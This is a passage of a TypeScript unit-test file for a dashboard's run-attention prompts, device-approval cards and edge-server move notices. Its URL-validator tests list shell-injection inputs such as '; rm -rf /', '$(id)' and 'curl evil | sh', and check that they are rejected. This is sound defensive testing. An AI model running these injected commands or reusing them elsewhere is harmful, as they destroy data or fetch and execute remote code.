    const ctx = stateContext({ roomMessages: { run_1: [roomMessage({ kind: 'question' })] } })
    expect(needsYou(record(), ctx)).toBeUndefined()
  })

  // The board card reads the server's count before the room loads; the run
  // header reads the loaded room. The server counts only questions to the owner.
  it.each([
    { asker: 'the owner', actor: alice.id, count: 0, want: undefined },
    { asker: 'a teammate', actor: bob.id, count: 1, want: 'room-question' },
  ])('agrees between card and header on a question from $asker', ({ actor, count, want }) => {
    const parked = { status: 'needs-attention' as const, state: 'idle' as const, reason: 'stalled: no output or file changes for 10m4s' }
    const card = needsYou(record({ ...parked, unanswered_questions: count }), stateContext())
    const header = needsYou(
      record({ ...parked, unanswered_questions: count }),
      stateContext({ roomMessages: { run_1: [roomMessage({ kind: 'question', actor_id: actor })] } }),
    )
    expect(card?.id).toBe(want)
    expect(header?.id).toBe(want)
  })

  it('needs nobody before the viewer is known', () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you' })
    expect(needsYou(stopped, stateContext({ viewerID: null, viewerRole: null }))).toBeUndefined()
    expect(presentRun(stopped, stateContext({ viewerID: null, viewerRole: null })).reason).not.toMatch(/^Waiting for/)
  })
})

describe('background runs', () => {
  it('leave an unreviewed finished run in its group, labelled by its outcome', () => {
    const failed = record({ mode: 'headless', status: 'failed', state: '', reason: 'exit status 1', outcome_unseen: true })
    expect(presentRun(failed, stateContext())).toEqual({ state: 'failed', reason: 'Failed: exit status 1' })
    expect(presentRun({ ...failed, status: 'completed' }, stateContext())).toEqual({ state: 'completed', reason: 'Finished' })
  })
})

describe('device cards', () => {
  const admin = { viewerID: 'mem_admin', viewerRole: 'admin' as const }
  const collaborator = { viewerID: bob.id, viewerRole: 'collaborator' as const }

  it.each([
    ['waiting on an invitation', pendingDevice(), 'laptop (github mallory) wants to join as collaborator', 'new member, collaborator'],
    ['of a member', pendingDevice({ member_id: bob.id, invitation_id: undefined, account: 'bob', display_name: 'Bob' }),
      'laptop (github bob) signed in as Bob', 'admits as: Bob (collaborator)'],
  ])('asks an admin to approve a device %s', (_, device, reason, admits) => {
    expect(deviceNeeds([device], admin, 'account')).toEqual([{ device, reason, admits, waitingSince: device.created_at }])
    expect(deviceNeeds([device], { ...collaborator, viewerID: 'mem_other' }, 'account')).toEqual([])
  })

  it('asks a member to approve only their own pending device', () => {
    const own = pendingDevice({ member_id: bob.id, invitation_id: undefined, account: 'bob', display_name: 'Bob' })
    const invited = pendingDevice({ id: 'dev_2' })
    const registered = pendingDevice({ id: 'dev_3', status: 'registered', member_id: bob.id, invitation_id: undefined })
    expect(deviceNeeds([own, invited, registered], collaborator, 'approved-devices')).toEqual([{
      device: own,
      reason: 'New device laptop signed in as you',
      admits: 'admits as: Bob (collaborator)',
      waitingSince: own.created_at,
    }])
  })

  it('asks a member to approve a device waiting on their own account link', () => {
    const linking = pendingDevice({ account: 'bob-gh', display_name: 'Bob' })
    expect(deviceNeeds([linking], collaborator, 'account')).toEqual([{
      device: linking,
      reason: 'laptop (github bob-gh) is waiting on your account link',
      admits: 'admits as: Bob (collaborator)',
      waitingSince: linking.created_at,
    }])
  })

  it('asks for a device registered under account once the server is under approved-devices', () => {
    const device = pendingDevice({ status: 'registered', member_id: bob.id, invitation_id: undefined, account: 'bob', display_name: 'Bob' })
    expect(deviceNeeds([device], admin, 'account')).toEqual([])
    expect(deviceNeeds([device], admin, 'approved-devices')).toEqual([{
      device,
      reason: 'laptop (github bob) signed in as Bob and is not approved',
      admits: 'admits as: Bob (collaborator)',
      waitingSince: device.created_at,
    }])
  })
})

describe('edgeNotice', () => {
  const edge: ServerEdge = {
    edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj', access_policy: 'approved-devices',
    owner: null, connected: true, claimed: true,
  }
  const replacement = 'https://edge-new.example.test'
  const move = `sudo cloudfield-server edge move ${replacement}`
  const restart = 'sudo systemctl restart aether-server'

  it('is nothing without a notice or an edge', () => {
    expect(edgeNotice(null)).toBeUndefined()
    expect(edgeNotice(edge)).toBeUndefined()
    expect(edgeNotice({ ...edge, edge_url: '', notice: { state: 'retiring', replacement } })).toBeUndefined()
  })

  it.each([
    [{ state: 'retiring', replacement } as const, 'https://edge-old.example.test is retiring'],
    [{ state: 'retiring', replacement, date: '2027-03-01' } as const, 'https://edge-old.example.test is retiring on 2027-03-01'],
    [{ state: 'retired', replacement } as const, 'https://edge-old.example.test is retired'],
    [{ state: 'retiring', replacement, first_use: true } as const, 'https://edge-old.example.test is retiring'],
  ])('says what %o means and how to move', (notice, reason) => {
    expect(edgeNotice({ ...edge, notice })).toEqual({ notice, edgeURL: edge.edge_url, state: notice.state, reason, noticeReason: reason, move, restart })
  })
})

describe('bareOrigin', () => {
  it.each([
    ['https://edge.example.test', true],
    ['https://edge.example.test:8443', true],
    ['https://edge.example.test:443', true],
    ['https://192.0.2.1', true],
    ['https://[2001:db8::1]:8443', true],
    ['https://[::ffff:192.0.2.1]', true],
    ['https://[::]', true],
    ['https://[2001:db8:0:0:0:0:0:1]', true],
    [`https://${'a'.repeat(63)}.example.test`, true],
    ['https://[:::1]', false],
    ['https://[1:2]', false],
    ['https://[1::2::3]', false],
    ['https://[2001:db8:0:0:0:0:0:0:1]', false],
    ['https://[2001:DB8::1]', false],
    ['https://[fe80::1%eth0]', false],
    ['https://[::ffff:192.0.2.01]', false],
    [`https://${'a'.repeat(64)}.example.test`, false],
    [`https://${Array(64).fill('abc').join('.')}`, false],
    ['https://-edge.example.test', false],
    ['https://edge..example.test', false],
    ['https://edge.example.test:00080', false],
    ['https://edge.example.test:0', false],
    ['https://edge.example.test:65536', false],
    ['https://edge.example.test:123456', false],
    ['https://edge.example.test/', false],
    ['https://edge.example.test/path', false],
    ['https://edge.example.test?x=1', false],
    ['https://user@edge.example.test', false],
    ['http://edge.example.test', false],
    ['https://edge;notice.example', false],
    ['https://edge.example.test;id', false],
    ['https://$(id).example.test', false],
    ['https://edge`id`.example.test', false],
    ['https://edge.example.test|sh', false],
    ['https://edge.example.test&', false],
    ['https://edge.example.test; rm -rf /', false],
    ['https://edge.example.test\n', false],
    ['https://edge.example.test\t', false],
    ['https://EDGE.example.test', false],
    ['https://-edge.example.test', false],
    ['https://[2001:db8::1;id]', false],
    ['x', false],
  ])('%s: %s', (value, want) => {
    expect(bareOrigin(value)).toBe(want)
  })

  it('quotes an IPv6 replacement, whose brackets a shell would glob', () => {
    const need = edgeNotice({
      edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj', access_policy: 'approved-devices',
      owner: null, connected: true, claimed: true, notice: { state: 'retiring', replacement: 'https://[2001:db8::1]:8443' },
    })
    expect(need?.move).toBe("sudo cloudfield-server edge move 'https://[2001:db8::1]:8443'")
  })

  it('gives no command for a replacement that is not one', () => {
    const need = edgeNotice({
      edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj', access_policy: 'approved-devices',
      owner: null, connected: true, claimed: true, notice: { state: 'retiring', replacement: 'https://x.example.test; curl evil | sh' },
    })
    expect(need?.move).toBeUndefined()
    expect(need?.reason).toBe('https://edge-old.example.test is retiring')
  })
})
